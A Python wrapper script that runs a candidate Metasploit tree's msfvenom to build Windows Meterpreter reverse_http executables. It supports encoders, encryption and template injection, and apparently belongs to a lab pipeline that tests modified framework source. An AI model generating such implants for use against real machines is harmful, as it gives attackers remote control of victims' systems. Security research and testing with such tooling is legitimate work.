#!/usr/bin/env python3
"""Generate a Metasploit payload from candidate metasploit-framework source.

The tool runs the candidate worktree's own ``msfvenom`` with that tree on
Ruby's load path, so edits to the framework's payload/stager/loader modules
(and candidate-local ``data/meterpreter`` overrides, when present) are compiled
into the generated executable.

Example (matching the lab setup):

    plugin/metasploit/agent_compile.py \
        --root . \
        --payload windows/x64/meterpreter/reverse_http \
        --lhost 192.168.88.13 --lport 8888 \
        --format exe --out tmp/msf_http_8888.exe

MutaGen-ICE runs this from the candidate worktree with ``--root .``. Output
paths are resolved relative to the current directory; progress goes to stderr
and the resulting path is printed on stdout.
"""

from __future__ import annotations

import argparse
import os
import shutil
import subprocess
import sys
from pathlib import Path

DEFAULT_PAYLOAD = "windows/x64/meterpreter/reverse_http"
DEFAULT_FORMAT = "exe"


def info(message: str) -> None:
    print(message, file=sys.stderr)


def die(message: str, code: int = 1) -> None:
    print(f"metasploit-agent-compile: error: {message}", file=sys.stderr)
    raise SystemExit(code)


def resolve_root(explicit: str | None) -> Path:
    raw = explicit or os.environ.get("MSF_ROOT") or "."
    root = Path(raw).expanduser().resolve()
    if not root.is_dir():
        die(f"candidate source tree not found: {root}")
    for rel in ("msfvenom", "lib", "modules"):
        if not (root / rel).exists():
            die(f"not a metasploit-framework source tree: {root} (missing {rel})")
    if not (root / "msfvenom").is_file():
        die(f"msfvenom is not a file in candidate source tree: {root / 'msfvenom'}")
    return root


def resolve_ruby(explicit: str | None, root: Path) -> str:
    candidates: list[Path] = []
    if explicit:
        candidates.append(Path(explicit).expanduser())
    env_ruby = os.environ.get("MSF_RUBY")
    if env_ruby:
        candidates.append(Path(env_ruby).expanduser())

    version = ""
    version_file = root / ".ruby-version"
    if version_file.is_file():
        try:
            version = version_file.read_text(encoding="utf-8").strip()
        except OSError:
            version = ""
    if version:
        # rbenv keeps per-version binaries here; prefer the version pinned by
        # the candidate tree over whatever ruby happens to be first on PATH.
        candidates.append(Path.home() / ".rbenv" / "versions" / version / "bin" / "ruby")
        candidates.append(Path.home() / ".rbenv" / "versions" / version.removeprefix("ruby-") / "bin" / "ruby")

    for candidate in candidates:
        if candidate.is_file() and os.access(candidate, os.X_OK):
            return str(candidate.resolve())
    if explicit or env_ruby:
        bad = str(candidates[0]) if candidates else str(explicit or env_ruby)
        die(f"Ruby executable not found or not executable: {bad}")

    found = shutil.which("ruby")
    if not found:
        die("Ruby executable not found on PATH; pass --ruby or set MSF_RUBY")
    return found


def parse_option(value: str) -> tuple[str, str]:
    if "=" not in value:
        raise argparse.ArgumentTypeError(
            f"invalid --option {value!r}; expected KEY=VALUE"
        )
    key, val = value.split("=", 1)
    key = key.strip()
    if not key:
        raise argparse.ArgumentTypeError(f"invalid --option {value!r}; empty key")
    return key, val


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="metasploit-agent-compile",
        description="Generate a Metasploit payload using the candidate msfvenom.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--root", metavar="DIR", default=None, help="candidate metasploit-framework source tree (default: .)")
    parser.add_argument("--ruby", metavar="BIN", default=None, help="Ruby interpreter (default: pinned .ruby-version / PATH)")
    parser.add_argument("-p", "--payload", default=DEFAULT_PAYLOAD, help=f"payload module (default: {DEFAULT_PAYLOAD})")
    parser.add_argument("--lhost", default=None, help="LHOST datastore option")
    parser.add_argument("--lport", type=int, default=None, help="LPORT datastore option")
    parser.add_argument("-f", "--format", default=DEFAULT_FORMAT, help=f"output format (default: {DEFAULT_FORMAT})")
    parser.add_argument("-o", "--out", required=True, help="output payload path")
    parser.add_argument("-e", "--encoder", default=None, help="encoder module passed to msfvenom")
    parser.add_argument("-i", "--iterations", type=int, default=None, help="encoder iterations")
    parser.add_argument("-b", "--bad-chars", default=None, help="bad characters to avoid")
    parser.add_argument("-n", "--nops", type=int, default=None, help="NOP sled length")
    parser.add_argument("-s", "--space", type=int, default=None, help="maximum payload size")
    parser.add_argument("-a", "--arch", default=None, help="target architecture")
    parser.add_argument("--platform", default=None, help="target platform")
    parser.add_argument("--template", default=None, help="executable template path")
    parser.add_argument("-k", "--keep", action="store_true", help="preserve template behaviour (inject as new thread)")
    parser.add_argument("--smallest", action="store_true", help="use msfvenom --smallest")
    parser.add_argument("--encrypt", default=None, help="payload encryption format")
    parser.add_argument("--encrypt-key", default=None, help="payload encryption key")
    parser.add_argument("--encrypt-iv", default=None, help="payload encryption IV")
    parser.add_argument(
        "--option",
        dest="options",
        action="append",
        default=[],
        type=parse_option,
        metavar="KEY=VALUE",
        help="extra msfvenom datastore option, repeatable (e.g. --option HttpUserAgent=foo)",
    )
    parser.add_argument("--timeout", type=float, default=300.0, help="generation timeout seconds (default: 300)")
    return parser.parse_args(argv)


def build_command(root: Path, ruby: str, args: argparse.Namespace) -> tuple[list[str], list[tuple[str, str]]]:
    """Build the msfvenom argv and ordered KEY=VALUE datastore options."""
    cmd = [ruby, str(root / "msfvenom"), "-p", args.payload]
    datastore: list[tuple[str, str]] = []
    if args.lhost is not None:
        # Keep LHOST as a bare datastore option; msfvenom understands both
        # positional KEY=VALUE and --option.
        datastore.append(("LHOST", str(args.lhost)))
    if args.lport is not None:
        datastore.append(("LPORT", str(args.lport)))
    datastore.extend(args.options)
    for key, value in datastore:
        cmd.append(f"{key}={value}")

    if args.encoder:
        cmd += ["-e", args.encoder]
    if args.iterations is not None:
        cmd += ["-i", str(args.iterations)]
    if args.bad_chars is not None:
        cmd += ["-b", args.bad_chars]
    if args.nops is not None:
        cmd += ["-n", str(args.nops)]
    if args.space is not None:
        cmd += ["-s", str(args.space)]
    if args.arch:
        cmd += ["-a", args.arch]
    if args.platform:
        cmd += ["--platform", args.platform]
    if args.template:
        cmd += ["--template", args.template]
    if args.keep:
        cmd.append("-k")
    if args.smallest:
        cmd.append("--smallest")
    if args.encrypt:
        cmd += ["--encrypt", args.encrypt]
    if args.encrypt_key:
        cmd += ["--encrypt-key", args.encrypt_key]
    if args.encrypt_iv:
        cmd += ["--encrypt-iv", args.encrypt_iv]
    cmd += ["-f", args.format, "-o", args.out]
    return cmd, datastore


def main(argv: list[str] | None = None) -> int:
    args = parse_args(argv)
    root = resolve_root(args.root)
    ruby = resolve_ruby(args.ruby, root)

    out_path = Path(args.out)
    if not out_path.is_absolute():
        out_path = (Path.cwd() / out_path).resolve()
    out_path.parent.mkdir(parents=True, exist_ok=True)
    # Avoid leaving a previous candidate's artifact in place if generation fails.
    try:
        if out_path.exists() or out_path.is_symlink():
            out_path.unlink()
    except OSError as exc:
        die(f"failed to remove existing output {out_path}: {exc}")

    args.out = str(out_path)
    cmd, _ = build_command(root, ruby, args)
    env = os.environ.copy()
    env["BUNDLE_GEMFILE"] = str(root / "Gemfile")
    ruby_bin_dir = str(Path(ruby).resolve().parent)
    env["PATH"] = ruby_bin_dir + os.pathsep + env.get("PATH", "")

    info(f"[*] generating {args.payload} with candidate msfvenom from {root} ...")
    try:
        result = subprocess.run(
            cmd,
            cwd=root,
            env=env,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=max(args.timeout, 1.0),
        )
    except FileNotFoundError as exc:
        die(f"Ruby executable not found ({ruby}): {exc}")
    except subprocess.TimeoutExpired:
        die(f"msfvenom timed out after {args.timeout:g}s")

    if result.stdout.strip():
        print(result.stdout.rstrip(), file=sys.stderr)
    if result.stderr.strip():
        print(result.stderr.rstrip(), file=sys.stderr)
    if result.returncode != 0:
        detail = (result.stdout + "\n" + result.stderr).strip()
        die(f"msfvenom failed (exit {result.returncode}):\n{detail[-2000:]}")
    if not out_path.is_file():
        die(f"msfvenom reported success but {out_path} was not produced")
    if out_path.stat().st_size == 0:
        die(f"msfvenom produced an empty payload: {out_path}")
    info(f"[+] payload written to {out_path} ({out_path.stat().st_size} bytes)")
    print(str(out_path))
    return 0


if __name__ == "__main__":
    sys.exit(main())
